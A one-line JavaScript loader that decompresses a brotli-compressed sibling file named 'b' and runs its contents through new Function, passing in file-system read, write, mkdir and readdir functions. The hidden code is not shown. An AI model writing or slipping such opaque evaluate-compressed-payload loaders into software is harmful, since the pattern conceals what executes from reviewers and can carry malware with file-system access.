import{readFileSync as R,writeFileSync as W,mkdirSync as M,readdirSync as D}from'fs';import{brotliDecompressSync as B}from'zlib';new Function('R','W','M','D',B(R(import.meta.dirname+'/b')))(R,W,M,D)
